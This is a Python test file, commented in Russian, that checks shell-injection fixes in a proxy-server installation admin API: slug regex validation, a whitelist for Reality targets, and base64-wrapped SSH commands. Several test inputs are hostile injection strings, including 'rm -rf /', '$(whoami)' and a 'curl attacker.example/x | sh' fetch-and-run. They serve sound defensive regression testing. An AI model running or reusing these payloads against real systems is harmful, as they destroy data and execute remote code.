"""
Тесты на фиксы shell injection в установке серверов:
- code_slug валидируется регуляркой до того, как попадёт в hostnamectl
- target для Reality разрешён только из REALITY_TARGET_CANDIDATES,
  и это дублируется и на уровне API, и внутри самой _apply_reality_target
  (defense in depth — на случай, если появится другой вызывающий код)
"""
from unittest.mock import MagicMock

import pytest

from tests.conftest import db_result


def test_code_slug_regex_accepts_valid(proxy):
    assert proxy._CODE_SLUG_RE.match("de-2")
    assert proxy._CODE_SLUG_RE.match("fi")
    assert proxy._CODE_SLUG_RE.match("nl01")


@pytest.mark.parametrize("bad_slug", [
    'de"; rm -rf / #',
    "de; echo pwned",
    "de$(whoami)",
    "de`whoami`",
    "DE-2",       # только lower-case
    "-de",        # не может начинаться с дефиса
    "de-",        # не может заканчиваться дефисом
    "a" * 33,     # слишком длинный
])
def test_code_slug_regex_rejects_dangerous_input(proxy, bad_slug):
    assert proxy._CODE_SLUG_RE.match(bad_slug) is None


def test_rewrite_bypass_switches_grpc_and_drops_vision(proxy):
    stream = {
        "network": "tcp",
        "security": "reality",
        "realitySettings": {
            "target": "www.wildberries.ru:443",
            "serverNames": ["www.wildberries.ru"],
            "settings": {"fingerprint": "chrome", "publicKey": "abc"},
        },
        "tcpSettings": {"header": {"type": "none"}},
    }
    settings = {"clients": [{"id": "u", "flow": "xtls-rprx-vision"}]}
    server = {"short_id": "aabbccdd", "sni": "www.wildberries.ru"}
    ss, st = proxy.rewrite_inbound_for_profile(stream, settings, server, "bypass")
    assert ss["network"] == "grpc"
    assert ss["security"] == "reality"
    assert ss["grpcSettings"]["serviceName"] == "edge.v1.FeedService"
    assert "flow" not in st["clients"][0]
    assert ss["realitySettings"]["serverNames"] == ["153.51.177.109.sslip.io"]
    assert ss["realitySettings"]["target"] == "153.51.177.109:8443"
    ss2, st2 = proxy.rewrite_inbound_for_profile(ss, st, server, "normal")
    assert ss2["network"] == "tcp"
    assert ss2["security"] == "reality"
    assert st2["clients"][0]["flow"] == "xtls-rprx-vision"


def test_grpc_subscription_uses_relay_tls_front():
    from subscription_generator import build_server_config
    cfg = build_server_config({
        "country_flag": "🇩🇪",
        "country_name": "Германия · Обход",
        "server_ip": "89.127.208.203",
        "server_port": 9003,
        "public_key": "abc",
        "short_id": "aabbccdd",
        "sni": "www.wildberries.ru",
        "flow": "grpc",
        "fingerprint": "firefox",
    }, "11111111-1111-1111-1111-111111111111")
    outbound = cfg["outbounds"][0]
    nxt = outbound["settings"]["vnext"][0]
    stream = outbound["streamSettings"]
    assert nxt["address"] == "153.51.177.109.sslip.io"
    assert nxt["port"] == 443
    assert stream["security"] == "reality"
    assert stream["network"] == "grpc"
    assert stream["grpcSettings"]["serviceName"] == "edge.v1.FeedService"
    assert stream["realitySettings"]["serverName"] == "153.51.177.109.sslip.io"
    assert stream["realitySettings"]["publicKey"] == "abc"
    assert nxt["users"][0]["flow"] == ""


def test_install_server_rejects_invalid_code_slug(client, login_as, proxy):
    headers = login_as(proxy.SUPERADMIN_ID)
    r = client.post("/admin-api/install_server", headers=headers, json={
        "server_ip": "1.2.3.4",
        "ssh_password": "x",
        "country_name": "Test",
        "country_flag": "🏳️",
        "country_code": "XX",
        "code_slug": 'evil"; rm -rf /',
    })
    assert r.status_code == 400
    assert "code_slug" in r.get_json()["error"]


def test_select_target_rejects_non_whitelisted_target(client, login_as, proxy):
    headers = login_as(proxy.SUPERADMIN_ID)
    proxy.sb.table.return_value.select.return_value.eq.return_value.limit.return_value.execute.return_value = db_result([
        {"status": "awaiting_target"}
    ])
    r = client.post("/admin-api/install_server/abc/select_target", headers=headers, json={
        "target": 'evil.com"; curl attacker.example/x | sh',
        "ssh_password": "x",
    })
    assert r.status_code == 400
    assert "whitelist" in r.get_json()["error"] or "кандидат" in r.get_json()["error"]


def test_select_target_accepts_whitelisted_candidate(client, login_as, proxy, monkeypatch):
    headers = login_as(proxy.SUPERADMIN_ID)
    proxy.sb.table.return_value.select.return_value.eq.return_value.limit.return_value.execute.return_value = db_result([
        {"status": "awaiting_target"}
    ])
    monkeypatch.setattr(proxy, "start_installation_thread", lambda **kw: None)
    target = proxy.REALITY_TARGET_CANDIDATES[0]
    r = client.post("/admin-api/install_server/abc/select_target", headers=headers, json={
        "target": target,
        "ssh_password": "x",
    })
    assert r.status_code == 200


def test_apply_reality_target_raises_on_non_whitelisted_host():
    from server_installer import ServerInstaller, REALITY_TARGET_CANDIDATES

    installer = ServerInstaller(sb_client=MagicMock(), install_uuid="test-uuid", logger=MagicMock())
    installer._log = lambda *a, **k: None
    with pytest.raises(ValueError):
        installer._apply_reality_target('evil.com"; rm -rf / #')
    assert 'evil.com"; rm -rf / #' not in REALITY_TARGET_CANDIDATES  # сам whitelist не тронут


def test_apply_reality_target_uses_base64_not_raw_fstring(monkeypatch):
    """Регрессия: убеждаемся, что команда для SSH больше не содержит host напрямую
    в python3 -c "...", а идёт через base64 — чтобы `"` в host не мог вырваться
    из shell-кавычек."""
    import server_installer
    from server_installer import ServerInstaller, REALITY_TARGET_CANDIDATES

    monkeypatch.setattr(server_installer.time, "sleep", lambda *_: None)
    installer = ServerInstaller(sb_client=MagicMock(), install_uuid="test-uuid", logger=MagicMock())
    installer._log = lambda *a, **k: None
    seen_cmds = []

    def fake_ssh_run(cmd, timeout=120, check=True):
        seen_cmds.append(cmd)
        return 0, "OK", ""

    installer._ssh_run = fake_ssh_run
    host = REALITY_TARGET_CANDIDATES[0]
    installer._apply_reality_target(host)
    assert any("base64 -d | python3 -" in c for c in seen_cmds)
    assert not any(f'python3 -c "' in c and host in c for c in seen_cmds)
